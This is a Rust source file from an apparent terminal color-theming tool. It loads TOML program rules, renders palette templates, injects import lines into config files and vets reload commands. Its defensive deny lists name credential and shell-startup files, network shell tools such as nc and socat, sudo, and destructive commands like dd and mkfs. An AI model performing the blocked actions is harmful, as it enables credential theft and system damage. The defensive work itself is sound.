//! Program rules definition, TOML deserialization, and safe configuration injection.

use serde::{Deserialize, Serialize};
use std::fs;
use std::io::ErrorKind;
use std::path::{Component, Path, PathBuf};

use crate::config::AppPaths;
use crate::core::GeneratedPalette;
use crate::error::{Result, TermonetError};
use crate::template::backup::{ensure_master_backup, safe_write};
use crate::template::engine::TemplateEngine;

const FORBIDDEN_HOME_SUBPATHS: &[&str] = &[
    ".ssh",
    ".gnupg",
    ".pki",
    ".aws",
    ".kube",
    ".docker",
    ".local/share/keyrings",
    ".netrc",
    ".git-credentials",
    ".npmrc",
    ".pypirc",
    ".cargo/credentials.toml",
    ".bashrc",
    ".bash_profile",
    ".bash_login",
    ".profile",
    ".zshrc",
    ".zshenv",
    ".zprofile",
    ".zlogin",
    ".config/fish/config.fish",
    ".xinitrc",
    ".xprofile",
    ".xsession",
    ".config/autostart",
    ".config/systemd/user",
    ".local/bin",
    "bin",
    ".config/termonet",
    ".local/state/termonet",
];

fn sanitize_rule_id(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len());
    for ch in raw.chars() {
        if ch == '/' || ch == '\\' || ch.is_control() {
            out.push('_');
        } else {
            for lc in ch.to_lowercase() {
                out.push(lc);
            }
        }
    }
    if out == "." || out == ".." {
        "_".to_string()
    } else {
        out
    }
}

fn resolve_canonical_destination(path: &Path) -> Result<PathBuf> {
    match fs::symlink_metadata(path) {
        Ok(_) => fs::canonicalize(path).map_err(|e| {
            TermonetError::Io(std::io::Error::new(
                e.kind(),
                format!("Cannot resolve destination {}: {}", path.display(), e),
            ))
        }),
        Err(e) if e.kind() == ErrorKind::NotFound => {
            let mut tail: Vec<std::ffi::OsString> = Vec::new();
            let mut cur = path;
            loop {
                match fs::symlink_metadata(cur) {
                    Ok(_) => {
                        let mut resolved = fs::canonicalize(cur)?;
                        for comp in tail.into_iter().rev() {
                            if comp == ".." {
                                resolved.pop();
                            } else if comp != "." {
                                resolved.push(comp);
                            }
                        }
                        return Ok(resolved);
                    }
                    Err(err) if err.kind() == ErrorKind::NotFound => {
                        if let Some(name) = cur.file_name() {
                            tail.push(name.to_os_string());
                            cur = cur.parent().unwrap_or_else(|| Path::new(""));
                            if cur.as_os_str().is_empty() {
                                let base = if path.is_absolute() {
                                    PathBuf::from("/")
                                } else {
                                    std::env::current_dir()?
                                };
                                let mut resolved = fs::canonicalize(base)?;
                                for comp in tail.into_iter().rev() {
                                    if comp == ".." {
                                        resolved.pop();
                                    } else if comp != "." {
                                        resolved.push(comp);
                                    }
                                }
                                return Ok(resolved);
                            }
                        } else {
                            return Ok(path.to_path_buf());
                        }
                    }
                    Err(err) => return Err(err.into()),
                }
            }
        }
        Err(e) => Err(e.into()),
    }
}

#[cfg(test)]
fn is_isolated_test_temp_path(resolved: &Path) -> bool {
    let canon_tmp = fs::canonicalize(std::env::temp_dir()).unwrap_or_else(|_| std::env::temp_dir());
    let Ok(rel) = resolved.strip_prefix(&canon_tmp) else {
        return false;
    };
    matches!(
        rel.components().next(),
        Some(Component::Normal(first)) if first.to_string_lossy().starts_with("termonet_")
    )
}

/// Validates that a rule's destination (`output_path` or `target_config`) resolves inside
/// the user's home directory and does not target forbidden system, credential, shell,
/// autostart, or Termonet internal configuration/state paths.
pub fn check_target_path_safety(path: &Path) -> Result<()> {
    let resolved = resolve_canonical_destination(path)?;
    let home = AppPaths::home_dir().ok_or_else(|| {
        TermonetError::Config("Unable to determine user home directory for path validation".into())
    })?;
    let canon_home = fs::canonicalize(&home).unwrap_or(home);

    if let Ok(rel) = resolved.strip_prefix(&canon_home) {
        if rel.as_os_str().is_empty() {
            return Err(TermonetError::Config(format!(
                "Refusing to overwrite user home directory: {}",
                path.display()
            )));
        }
        for forbidden in FORBIDDEN_HOME_SUBPATHS {
            let forbidden_path = Path::new(forbidden);
            if rel == forbidden_path || rel.starts_with(forbidden_path) {
                return Err(TermonetError::Config(format!(
                    "Refusing to write to protected path {}: matches forbidden location '~/{}'",
                    path.display(),
                    forbidden
                )));
            }
        }
        return Ok(());
    }

    #[cfg(test)]
    if is_isolated_test_temp_path(&resolved) {
        return Ok(());
    }

    Err(TermonetError::Config(format!(
        "Refusing to write path outside user home directory: {} (resolved to {})",
        path.display(),
        resolved.display()
    )))
}

/// Security classification of a `reload_cmd` hook command.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum HookTrustLevel {
    /// Standard, well-known safe reloader invocation (e.g. `pkill -USR1`, `hyprctl reload`).
    Green,
    /// Non-standard or custom command/script (allowed, shown with visual warning on install).
    Yellow,
    /// Dangerous command (privilege escalation, network fetch, shell injection, destructive/power ops).
    Red,
}

const RED_HOOK_COMMANDS: &[&str] = &[
    "sudo", "doas", "pkexec", "su", "run0", "curl", "wget", "nc", "ncat", "netcat", "socat", "ssh",
    "scp", "rsync", "ftp", "sftp", "eval", "exec", "base64", "python", "python2", "python3",
    "perl", "ruby", "node", "nodejs", "php", "lua", "awk", "rm", "rmdir", "shred", "dd", "fdisk",
    "parted", "chmod", "chown", "chgrp", "crontab", "at", "poweroff", "reboot", "shutdown", "halt",
    "init", "telinit",
];

const SHELL_INTERPRETERS: &[&str] = &["sh", "bash", "zsh", "dash", "ksh", "ash", "fish"];

fn is_red_command_segment(seg: &str, is_piped_target: bool) -> bool {
    let mut tokens = seg.split_whitespace().peekable();
    // Skip leading env assignments (`FOO=bar`) and benign prefix wrappers (`env`, `command`, `nohup`)
    while let Some(&tok) = tokens.peek() {
        let stripped = tok.trim_matches(|c| c == '\'' || c == '"');
        let base = stripped.rsplit('/').next().unwrap_or(stripped);
        if (stripped.contains('=') && !stripped.starts_with('='))
            || matches!(base, "env" | "command" | "nohup")
        {
            tokens.next();
            continue;
        }
        break;
    }

    let Some(cmd_tok) = tokens.next() else {
        return false;
    };
    let cmd_clean = cmd_tok.trim_matches(|c| c == '\'' || c == '"');
    let cmd_base = cmd_clean
        .rsplit('/')
        .next()
        .unwrap_or(cmd_clean)
        .to_ascii_lowercase();

    if cmd_base.starts_with("mkfs") || RED_HOOK_COMMANDS.contains(&cmd_base.as_str()) {
        return true;
    }

    let rest: Vec<&str> = tokens.collect();
    if SHELL_INTERPRETERS.contains(&cmd_base.as_str())
        && (is_piped_target
            || rest.iter().any(|&t| {
                let unq = t.trim_matches(|c| c == '\'' || c == '"');
                unq == "-c" || (unq.starts_with('-') && !unq.starts_with("--") && unq.contains('c'))
            }))
    {
        return true;
    }

    if cmd_base == "systemctl" && !rest.contains(&"--user") {
        return true;
    }

    false
}

/// Classifies a `reload_cmd` string into `Green`, `Yellow`, or `Red`.
#[must_use]
pub fn classify_reload_cmd(cmd: &str) -> HookTrustLevel {
    let trimmed = cmd.trim();
    if trimmed.is_empty() {
        return HookTrustLevel::Green;
    }

    if trimmed.chars().any(|c| c.is_control())
        || trimmed.contains("$(")
        || trimmed.contains('`')
        || trimmed.contains('>')
    {
        return HookTrustLevel::Red;
    }

    // Split on shell command separators (`;`, `&&`, `||`, `|`) to inspect every invoked command.
    let mut start = 0usize;
    let mut piped_next = false;
    let bytes = trimmed.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        let sep_len = if bytes[i] == b';' {
            Some((1usize, false))
        } else if i + 1 < bytes.len()
            && ((bytes[i] == b'&' && bytes[i + 1] == b'&')
                || (bytes[i] == b'|' && bytes[i + 1] == b'|'))
        {
            Some((2usize, false))
        } else if bytes[i] == b'|' {
            Some((1usize, true))
        } else {
            None
        };

        if let Some((len, next_is_pipe)) = sep_len {
            if is_red_command_segment(&trimmed[start..i], piped_next) {
                return HookTrustLevel::Red;
            }
            piped_next = next_is_pipe;
            i += len;
            start = i;
        } else {
            i += 1;
        }
    }
    if is_red_command_segment(&trimmed[start..], piped_next) {
        return HookTrustLevel::Red;
    }

    // Green allowlist requires a single simple command without shell metacharacters.
    let has_shell_meta = trimmed.contains(';')
        || trimmed.contains('&')
        || trimmed.contains('|')
        || trimmed.contains('<')
        || trimmed.contains('$')
        || trimmed.contains('(')
        || trimmed.contains(')')
        || trimmed.contains('\\');
    if !has_shell_meta {
        let tokens: Vec<&str> = trimmed.split_whitespace().collect();
        let is_green = match tokens.as_slice() {
            ["pkill", sig, target, ..]
                if matches!(
                    *sig,
                    "-USR1" | "-USR2" | "-HUP" | "-SIGUSR1" | "-SIGUSR2" | "-SIGHUP"
                ) && !target.is_empty() =>
            {
                true
            }
            ["killall", sig, target, ..]
                if matches!(
                    *sig,
                    "-USR1" | "-USR2" | "-HUP" | "-SIGUSR1" | "-SIGUSR2" | "-SIGHUP"
                ) && !target.is_empty() =>
            {
                true
            }
            [
                "hyprctl" | "swaymsg" | "makoctl" | "dunstctl" | "i3-msg",
                "reload",
            ] => true,
            ["kitten", "@", ..] => tokens.len() >= 3,
            _ => false,
        };
        if is_green {
            return HookTrustLevel::Green;
        }
    }

    HookTrustLevel::Yellow
}

/// Position where the import line should be injected into target config file.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "lowercase")]
pub enum ImportPosition {
    #[default]
    Top,
    Bottom,
}

/// Comment syntax variant used for enclosing Termonet marker blocks.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "lowercase")]
pub enum CommentStyle {
    #[default]
    Hash, // #
    BlockCss,   // /* ... */
    Slash,      // //
    DoubleDash, // -- (Lua, SQL, Haskell)
}

impl CommentStyle {
    /// Determines the appropriate comment style from a file path or extension.
    #[must_use]
    pub fn from_path<P: AsRef<Path>>(path: P) -> Self {
        let p = path.as_ref();
        match p.extension().and_then(|ext| ext.to_str()).unwrap_or("") {
            "css" | "rasi" => Self::BlockCss,
            "js" | "ts" | "jsonc" => Self::Slash,
            "lua" => Self::DoubleDash,
            _ => Self::Hash,
        }
    }

    /// Formats the opening block marker.
    #[must_use]
    pub fn begin_marker(self) -> &'static str {
        match self {
            Self::Hash => "# >>> termonet colors >>>",
            Self::BlockCss => "/* >>> termonet colors >>> */",
            Self::Slash => "// >>> termonet colors >>>",
            Self::DoubleDash => "-- >>> termonet colors >>>",
        }
    }

    /// Formats the closing block marker.
    #[must_use]
    pub fn end_marker(self) -> &'static str {
        match self {
            Self::Hash => "# <<< termonet colors <<<",
            Self::BlockCss => "/* <<< termonet colors <<< */",
            Self::Slash => "// <<< termonet colors <<<",
            Self::DoubleDash => "-- <<< termonet colors <<<",
        }
    }
}

fn default_rule_version() -> u32 {
    1
}

/// Rule definition for an individual target application.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ProgramRule {
    /// Canonical lowercase program identifier derived from `<id>.toml` filename (runtime metadata).
    #[serde(skip)]
    pub id: String,

    /// Schema and content version for auto-migration and updates.
    #[serde(default = "default_rule_version")]
    pub version: u32,

    /// Identifier or display name of the program (e.g. "Kitty", "Waybar").
    pub name: String,

    /// Filename of the minijinja template (e.g. "kitty.tmpl").
    pub template: String,

    /// Destination path where the rendered color palette should be saved.
    pub output_path: PathBuf,

    /// Optional target main configuration file to inject `import_line` into.
    pub target_config: Option<PathBuf>,

    /// Optional import directive (e.g. "include colors-termonet.conf" or "@import 'colors.css';").
    pub import_line: Option<String>,

    /// Where to place `import_line` if not already present.
    #[serde(default)]
    pub import_position: ImportPosition,

    /// Shell command to reload the application without restarting it.
    pub reload_cmd: Option<String>,

    /// Explicit comment style override. If `None`, deduced from `target_config` extension.
    pub comment_style: Option<CommentStyle>,
}

impl ProgramRule {
    /// Parses a single rule from TOML string.
    pub fn from_toml(content: &str) -> Result<Self> {
        let rule: Self = toml::from_str(content)?;
        Ok(rule)
    }

    /// Returns the canonical program ID (filename stem if set, otherwise sanitized lowercased `name`).
    #[must_use]
    pub fn effective_id(&self) -> String {
        if self.id.is_empty() {
            sanitize_rule_id(&self.name)
        } else {
            sanitize_rule_id(&self.id)
        }
    }

    /// Returns `true` if `enabled_programs` contains this rule's ID or display name (case-insensitive).
    #[must_use]
    pub fn matches_enabled_list(&self, enabled_programs: &[String]) -> bool {
        let id = self.effective_id();
        enabled_programs
            .iter()
            .any(|p| p.eq_ignore_ascii_case(&id) || p.eq_ignore_ascii_case(&self.name))
    }

    /// Resolves output path with user home tilde expansion.
    #[must_use]
    pub fn resolve_output_path(&self) -> PathBuf {
        AppPaths::expand_tilde(&self.output_path.to_string_lossy())
    }

    /// Resolves target configuration file path with user home tilde expansion.
    #[must_use]
    pub fn resolve_target_config(&self) -> Option<PathBuf> {
        self.target_config
            .as_ref()
            .map(|p| AppPaths::expand_tilde(&p.to_string_lossy()))
    }

    /// Returns the effective comment style for this rule.
    #[must_use]
    pub fn effective_comment_style(&self) -> CommentStyle {
        if let Some(style) = self.comment_style {
            return style;
        }
        if let Some(ref target) = self.target_config {
            return CommentStyle::from_path(target);
        }
        CommentStyle::Hash
    }

    /// Loads all available program rules from the user rules directory on disk.
    pub fn load_all() -> Result<Vec<Self>> {
        let (rules, _warnings) = Self::load_all_with_warnings()?;
        Ok(rules)
    }

    /// Loads all available program rules and collects non-fatal warnings for any malformed user rule files.
    pub fn load_all_with_warnings() -> Result<(Vec<Self>, Vec<String>)> {
        match AppPaths::rules_dir() {
            Ok(rules_dir) => Self::load_all_with_warnings_from(Some(rules_dir.as_path())),
            Err(e) => Ok((
                Vec::new(),
                vec![format!("Failed to resolve rules directory: {e}")],
            )),
        }
    }

    /// Loads rules from an explicit user rules directory on disk,
    /// returning non-fatal warnings for any malformed `.toml` files or directory read errors.
    pub fn load_all_with_warnings_from(
        rules_dir: Option<&Path>,
    ) -> Result<(Vec<Self>, Vec<String>)> {
        let mut rules_map: std::collections::HashMap<String, Self> =
            std::collections::HashMap::new();
        let mut warnings = Vec::new();

        // Scan user's rules directory
        if let Some(rules_dir) = rules_dir {
            match fs::read_dir(rules_dir) {
                Ok(entries) => {
                    let mut paths = Vec::new();
                    for entry_res in entries {
                        match entry_res {
                            Ok(entry) => {
                                let p = entry.path();
                                if p.extension().is_some_and(|ext| ext == "toml") {
                                    paths.push(p);
                                }
                            }
                            Err(e) => warnings.push(format!(
                                "Failed to inspect entry in {}: {}",
                                rules_dir.display(),
                                e
                            )),
                        }
                    }
                    paths.sort();

                    for path in paths {
                        let stem_id = path
                            .file_stem()
                            .and_then(|s| s.to_str())
                            .map(sanitize_rule_id)
                            .unwrap_or_default();
                        match fs::read_to_string(&path) {
                            Ok(content) => match Self::from_toml(&content) {
                                Ok(mut user_rule) => {
                                    if !stem_id.is_empty() {
                                        user_rule.id = stem_id;
                                    }
                                    let key = user_rule.effective_id();
                                    if rules_map.contains_key(&key) {
                                        warnings.push(format!(
                                            "Rule ID collision for '{}' from {}: overriding earlier rule",
                                            key,
                                            path.display()
                                        ));
                                    }
                                    rules_map.insert(key, user_rule);
                                }
                                Err(e) => warnings.push(format!(
                                    "Failed to parse rule {}: {}",
                                    path.display(),
                                    e
                                )),
                            },
                            Err(e) => warnings.push(format!(
                                "Failed to read rule {}: {}",
                                path.display(),
                                e
                            )),
                        }
                    }
                }
                Err(e) if e.kind() == ErrorKind::NotFound => {}
                Err(e) => warnings.push(format!(
                    "Failed to read rules directory {}: {}",
                    rules_dir.display(),
                    e
                )),
            }
        }

        let mut rules: Vec<_> = rules_map.into_values().collect();
        rules.sort_by(|a, b| {
            a.name
                .cmp(&b.name)
                .then_with(|| a.effective_id().cmp(&b.effective_id()))
        });
        Ok((rules, warnings))
    }

    /// Validates and resolves `self.template` strictly inside `templates_dir`, rejecting
    /// absolute paths, parent traversal (`..`), and symlinks escaping `templates_dir`.
    pub fn resolve_template_path_in(&self, templates_dir: &Path) -> Result<PathBuf> {
        let rel = Path::new(&self.template);
        if self.template.is_empty() || !rel.components().all(|c| matches!(c, Component::Normal(_)))
        {
            return Err(TermonetError::Template(format!(
                "Unsafe template path '{}' in rule '{}': must be a relative path without '..' or root prefix",
                self.template,
                self.effective_id()
            )));
        }

        let file_path = templates_dir.join(rel);
        let meta = fs::symlink_metadata(&file_path).map_err(|e| {
            if e.kind() == ErrorKind::NotFound {
                TermonetError::Template(format!(
                    "Template file '{}' not found on disk (try reinstalling via 'termonet --install {}')",
                    self.template,
                    self.effective_id()
                ))
            } else {
                TermonetError::Io(e)
            }
        })?;

        if meta.file_type().is_symlink() {
            return Err(TermonetError::Template(format!(
                "Refusing symlink template '{}' in rule '{}'",
                self.template,
                self.effective_id()
            )));
        }
        if !meta.is_file() {
            return Err(TermonetError::Template(format!(
                "Template path '{}' is not a regular file",
                file_path.display()
            )));
        }

        let canon_dir = fs::canonicalize(templates_dir)?;
        let canon_file = fs::canonicalize(&file_path)?;
        if !canon_file.starts_with(&canon_dir) {
            return Err(TermonetError::Template(format!(
                "Template path '{}' escapes templates directory",
                self.template
            )));
        }

        Ok(canon_file)
    }

    /// Retrieves the raw template content for this rule from the user templates directory.
    pub fn load_template_content(&self) -> Result<String> {
        let templates_dir = AppPaths::templates_dir().ok();
        self.load_template_content_from(templates_dir.as_deref())
    }

    /// Retrieves template content strictly from an explicit templates directory on disk.
    pub fn load_template_content_from(&self, templates_dir: Option<&Path>) -> Result<String> {
        let Some(dir) = templates_dir else {
            return Err(TermonetError::Template(format!(
                "Template file '{}' not found on disk (try reinstalling via 'termonet --install {}')",
                self.template,
                self.effective_id()
            )));
        };
        let file_path = self.resolve_template_path_in(dir)?;
        fs::read_to_string(&file_path).map_err(TermonetError::from)
    }

    /// Renders the template in memory, writes the output color palette,
    /// and safely injects the import directive into target configuration file.
    /// If `create_backups` is true, creates `.bak` and `.original` files;
    /// if false, updates target files cleanly and directly without backup clutter.
    pub fn apply(
        &self,
        engine: &TemplateEngine,
        palette: &GeneratedPalette,
        is_dark: bool,
        create_backups: bool,
    ) -> Result<()> {
        let templates_dir = AppPaths::templates_dir().ok();
        self.apply_from_templates_dir(
            engine,
            palette,
            is_dark,
            create_backups,
            templates_dir.as_deref(),
        )
    }

    /// Renders and applies the template reading from an explicit templates directory.
    pub fn apply_from_templates_dir(
        &self,
        engine: &TemplateEngine,
        palette: &GeneratedPalette,
        is_dark: bool,
        create_backups: bool,
        templates_dir: Option<&Path>,
    ) -> Result<()> {
        let template_content = self.load_template_content_from(templates_dir)?;
        let rendered = engine.render_string(&template_content, palette, is_dark)?;

        // 1. Write the rendered palette file (ephemeral generated target, no backup clutter needed)
        let output_dest = self.resolve_output_path();
        check_target_path_safety(&output_dest)?;
        safe_write(&output_dest, &rendered, false)?;

        // 2. Inject import line into target config if configured
        if let (Some(target_path), Some(import_line)) =
            (self.resolve_target_config(), &self.import_line)
        {
            check_target_path_safety(&target_path)?;
            let comment_style = self.effective_comment_style();

            let original_content = match fs::symlink_metadata(&target_path) {
                Ok(_) => {
                    ensure_master_backup(&target_path, create_backups)?;
                    fs::read_to_string(&target_path)?
                }
                Err(e) if e.kind() == ErrorKind::NotFound => String::new(),
                Err(e) => return Err(e.into()),
            };

            let updated_content = inject_import(
                &original_content,
                import_line,
                self.import_position,
                comment_style,
            )?;

            safe_write(&target_path, &updated_content, create_backups)?;
        }

        Ok(())
    }

    /// Returns the non-empty trimmed reload command if configured.
    #[must_use]
    pub fn effective_reload_cmd(&self) -> Option<&str> {
        self.reload_cmd
            .as_deref()
            .map(str::trim)
            .filter(|s| !s.is_empty())
    }

    /// Safely executes an arbitrary shell reload command in its own process group with a 2-second timeout.
    /// Rejects `HookTrustLevel::Red` commands unconditionally before spawning `sh`.
    /// Returns `true` if the process spawned and completed with a successful exit status.
    pub fn execute_hook_command(cmd: &str) -> bool {
        let trimmed = cmd.trim();
        if trimmed.is_empty() || classify_reload_cmd(trimmed) == HookTrustLevel::Red {
            return false;
        }
        crate::process::run_shell_in_process_group(trimmed, std::time::Duration::from_secs(2))
    }

    /// Spawns a reload command in its own process group and reaps it on a bounded background thread.
    /// Rejects `HookTrustLevel::Red` commands unconditionally before spawning `sh`.
    /// Returns `true` if the command was non-empty and successfully spawned.
    pub fn spawn_hook_detached(cmd: &str) -> bool {
        let trimmed = cmd.trim();
        if trimmed.is_empty() || classify_reload_cmd(trimmed) == HookTrustLevel::Red {
            return false;
        }
        crate::process::spawn_shell_detached_bounded(trimmed, std::time::Duration::from_secs(2))
    }

    /// Safely executes this rule's reload hook command synchronously if defined.
    /// Returns `true` if the hook command was executed successfully.
    pub fn execute_reload_hook(&self) -> bool {
        if let Some(cmd) = self.effective_reload_cmd() {
            Self::execute_hook_command(cmd)
        } else {
            false
        }
    }

    /// Spawns this rule's reload hook command without blocking the UI thread.
    /// Returns `true` if a non-empty hook command was spawned.
    pub fn spawn_reload_hook_detached(&self) -> bool {
        if let Some(cmd) = self.effective_reload_cmd() {
            Self::spawn_hook_detached(cmd)
        } else {
            false
        }
    }

    /// Renders the template, writes output files, updates target dotfiles,
    /// and optionally triggers the configured reload hook synchronously.
    /// Returns `Ok(true)` if the hook was executed successfully, or `Ok(false)` otherwise.
    pub fn apply_with_hook(
        &self,
        engine: &TemplateEngine,
        palette: &GeneratedPalette,
        is_dark: bool,
        create_backups: bool,
        run_hook: bool,
    ) -> Result<bool> {
        self.apply(engine, palette, is_dark, create_backups)?;
        if run_hook {
            Ok(self.execute_reload_hook())
        } else {
            Ok(false)
        }
    }

    /// Renders the template, writes output files, updates target dotfiles,
    /// and optionally triggers the reload hook asynchronously without blocking the TUI.
    pub fn apply_with_hook_detached(
        &self,
        engine: &TemplateEngine,
        palette: &GeneratedPalette,
        is_dark: bool,
        create_backups: bool,
        run_hook: bool,
    ) -> Result<bool> {
        let templates_dir = AppPaths::templates_dir().ok();
        self.apply_with_hook_detached_from(
            engine,
            palette,
            is_dark,
            create_backups,
            run_hook,
            templates_dir.as_deref(),
        )
    }

    /// Renders and applies the template from an explicit templates directory,
    /// optionally spawning the reload hook asynchronously.
    pub fn apply_with_hook_detached_from(
        &self,
        engine: &TemplateEngine,
        palette: &GeneratedPalette,
        is_dark: bool,
        create_backups: bool,
        run_hook: bool,
        templates_dir: Option<&Path>,
    ) -> Result<bool> {
        self.apply_from_templates_dir(engine, palette, is_dark, create_backups, templates_dir)?;
        if run_hook {
            Ok(self.spawn_reload_hook_detached())
        } else {
            Ok(false)
        }
    }
}

/// Extracts template version integer from comment headers (e.g. `termonet-version: 2`).
/// Defaults to 1 if not found.
#[must_use]
pub fn extract_template_version(content: &str) -> u32 {
    for line in content.lines().take(10) {
        if let Some(idx) = line.find("termonet-version:") {
            let rest = line[idx + "termonet-version:".len()..].trim();
            if let Ok(ver) = rest.split_whitespace().next().unwrap_or("").parse::<u32>() {
                return ver;
            }
        }
    }
    1
}

fn strip_block_comments_on_line(line: &str, in_block_comment: &mut bool) -> String {
    let mut active = String::with_capacity(line.len());
    let mut rest = line;
    while !rest.is_empty() {
        if *in_block_comment {
            if let Some(end_idx) = rest.find("*/") {
                *in_block_comment = false;
                rest = &rest[end_idx + 2..];
            } else {
                break;
            }
        } else if let Some(start_idx) = rest.find("/*") {
            active.push_str(&rest[..start_idx]);
            *in_block_comment = true;
            rest = &rest[start_idx + 2..];
        } else {
            active.push_str(rest);
            break;
        }
    }
    active
}

/// Injects or updates an import line within the content string, enclosed in Termonet marker comments.
///
/// If a Termonet block already exists, it is updated in-place.
/// If an existing legacy/pywal color import line exists, it is replaced with the Termonet block.
/// Otherwise, the block is prepended or appended according to `position`.
///
/// # Errors
/// Returns `TermonetError::Template` if an opening Termonet marker exists without a matching closing marker.
pub fn inject_import(
    content: &str,
    import_line: &str,
    position: ImportPosition,
    style: CommentStyle,
) -> Result<String> {
    let eol = if content.contains("\r\n") {
        "\r\n"
    } else {
        "\n"
    };
    let begin_marker = style.begin_marker();
    let end_marker = style.end_marker();
    let block = format!("{begin_marker}{eol}{import_line}{eol}{end_marker}");

    // Case 1: Termonet block already exists -> replace in-place
    if let Some(begin_idx) = content.find(begin_marker) {
        let Some(end_rel_idx) = content[begin_idx..].find(end_marker) else {
            return Err(TermonetError::Template(format!(
                "Found opening marker '{begin_marker}' without matching closing marker '{end_marker}'"
            )));
        };
        let end_idx = begin_idx + end_rel_idx + end_marker.len();
        let old_block_len = end_idx - begin_idx;
        let needed_cap = content.len() + block.len() - old_block_len;
        let mut result = String::with_capacity(needed_cap);
        result.push_str(&content[..begin_idx]);
        result.push_str(&block);
        result.push_str(&content[end_idx..]);
        return Ok(result);
    }

    // Case 2: Check for foreign / legacy color imports (e.g. pywal, old color includes)
    let starts_with_directive = |line: &str, kw: &str| -> bool {
        line.strip_prefix(kw).is_some_and(|rest| {
            rest.is_empty()
                || rest.starts_with(char::is_whitespace)
                || rest.starts_with('=')
                || rest.starts_with('(')
        })
    };

    let mut replaced = false;
    let mut in_block_comment = false;
    let mut result = String::with_capacity(content.len() + block.len() + 8);

    for line in content.lines() {
        let active = strip_block_comments_on_line(line, &mut in_block_comment);
        let active_trimmed = active.trim();
        let is_comment = active_trimmed.is_empty()
            || active_trimmed.starts_with('#')
            || active_trimmed.starts_with("//")
            || active_trimmed.starts_with("--");

        let is_legacy_color_import = if !is_comment && !in_block_comment {
            let lower = active_trimmed.to_ascii_lowercase();
            let has_color_target = lower.contains("termonet")
                || lower.contains("pywal")
                || lower.contains("/wal/")
                || lower.contains("\\wal\\")
                || lower.contains("colors-")
                || lower.contains("colors.")
                || lower.contains("\"colors\"")
                || lower.contains("'colors'");

            let has_import_syntax = starts_with_directive(&lower, "include")
                || starts_with_directive(&lower, "@import")
                || starts_with_directive(&lower, "@theme")
                || starts_with_directive(&lower, "source")
                || (starts_with_directive(&lower, "local") && lower.contains("require"))
                || lower.contains("require(")
                || lower.contains("require \"")
                || lower.contains("require '");

            has_color_target && has_import_syntax
        } else {
            false
        };

        if !replaced && is_legacy_color_import {
            result.push_str(&block);
            result.push_str(eol);
            replaced = true;
        } else {
            result.push_str(line);
            result.push_str(eol);
        }
    }

    if replaced {
        if !content.ends_with('\n') && result.ends_with(eol) {
            result.truncate(result.len() - eol.len());
        }
        return Ok(result);
    }

    // Case 3: Fresh insertion at Top or Bottom
    let out = match position {
        ImportPosition::Top => {
            if content.starts_with("#!") {
                // Keep shebang at line 0 if present
                if let Some(first_nl) = content.find('\n') {
                    let shebang = &content[..=first_nl];
                    let rest = &content[first_nl + 1..];
                    return Ok(format!("{shebang}{block}{eol}{rest}"));
                }
                return Ok(format!("{content}{eol}{block}{eol}"));
            }
            if content.is_empty() {
                format!("{block}{eol}")
            } else {
                format!("{block}{eol}{content}")
            }
        }
        ImportPosition::Bottom => {
            if content.is_empty() {
                format!("{block}{eol}")
            } else if content.ends_with('\n') {
                format!("{content}{block}{eol}")
            } else {
                format!("{content}{eol}{block}{eol}")
            }
        }
    };
    Ok(out)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_inject_fresh_bottom() {
        let original = "font_size 12.0\nenable_audio_bell no\n";
        let injected = inject_import(
            original,
            "include colors-termonet.conf",
            ImportPosition::Bottom,
            CommentStyle::Hash,
        )
        .unwrap();

        assert!(injected.starts_with("font_size 12.0\n"));
        assert!(injected.contains("# >>> termonet colors >>>"));
        assert!(injected.contains("include colors-termonet.conf"));
        assert!(injected.contains("# <<< termonet colors <<<"));
    }

    #[test]
    fn test_inject_fresh_top() {
        let original = "window {\n    border: 2px;\n}\n";
        let injected = inject_import(
            original,
            "@import 'colors.css';",
            ImportPosition::Top,
            CommentStyle::BlockCss,
        )
        .unwrap();

        assert!(injected.starts_with(
            "/* >>> termonet colors >>> */\n@import 'colors.css';\n/* <<< termonet colors <<< */"
        ));
        assert!(injected.contains("window {"));
    }

    #[test]
    fn test_update_existing_termonet_block() {
        let original = r#"# Main config
# >>> termonet colors >>>
include old-colors.conf
# <<< termonet colors <<<
other_setting yes
"#;
        let updated = inject_import(
            original,
            "include colors-termonet.conf",
            ImportPosition::Bottom,
            CommentStyle::Hash,
        )
        .unwrap();

        assert!(!updated.contains("include old-colors.conf"));
        assert!(updated.contains("include colors-termonet.conf"));
        // Ensure no duplicate markers were added
        assert_eq!(updated.matches("# >>> termonet colors >>>").count(), 1);
        assert_eq!(updated.matches("# <<< termonet colors <<<").count(), 1);
    }

    #[test]
    fn test_replace_legacy_pywal_import() {
        let original = r#"# Kitty configuration
font_family monospace
include ~/.cache/wal/colors-kitty.conf
cursor_shape beam
"#;
        let replaced = inject_import(
            original,
            "include colors-termonet.conf",
            ImportPosition::Bottom,
            CommentStyle::Hash,
        )
        .unwrap();

        assert!(!replaced.contains("~/.cache/wal/colors-kitty.conf"));
        assert!(replaced.contains("# >>> termonet colors >>>"));
        assert!(replaced.contains("include colors-termonet.conf"));
        assert!(replaced.contains("cursor_shape beam"));
    }

    #[test]
    fn test_load_all_returns_empty_when_no_rules_on_disk() {
        let temp_dir =
            std::env::temp_dir().join(format!("termonet_test_empty_rules_{}", std::process::id()));
        let _ = fs::remove_dir_all(&temp_dir);
        fs::create_dir_all(&temp_dir).unwrap();

        let (rules, warnings) = ProgramRule::load_all_with_warnings_from(Some(&temp_dir)).unwrap();
        assert!(rules.is_empty());
        assert!(warnings.is_empty());

        let _ = fs::remove_dir_all(&temp_dir);
    }

    #[test]
    fn test_rule_derives_id_from_filename_stem_and_matches_enabled_list() {
        let temp_dir =
            std::env::temp_dir().join(format!("termonet_test_rule_id_{}", std::process::id()));
        let _ = fs::remove_dir_all(&temp_dir);
        fs::create_dir_all(&temp_dir).unwrap();

        fs::write(
            temp_dir.join("gtk-4.toml"),
            r#"
version = 1
name = "GTK 4"
template = "gtk-4.tmpl"
output_path = "~/.config/gtk-4.0/colors.css"
"#,
        )
        .unwrap();

        let (rules, _) = ProgramRule::load_all_with_warnings_from(Some(&temp_dir)).unwrap();
        assert_eq!(rules.len(), 1);
        assert_eq!(rules[0].effective_id(), "gtk-4");
        assert!(rules[0].matches_enabled_list(&["gtk-4".to_string()]));
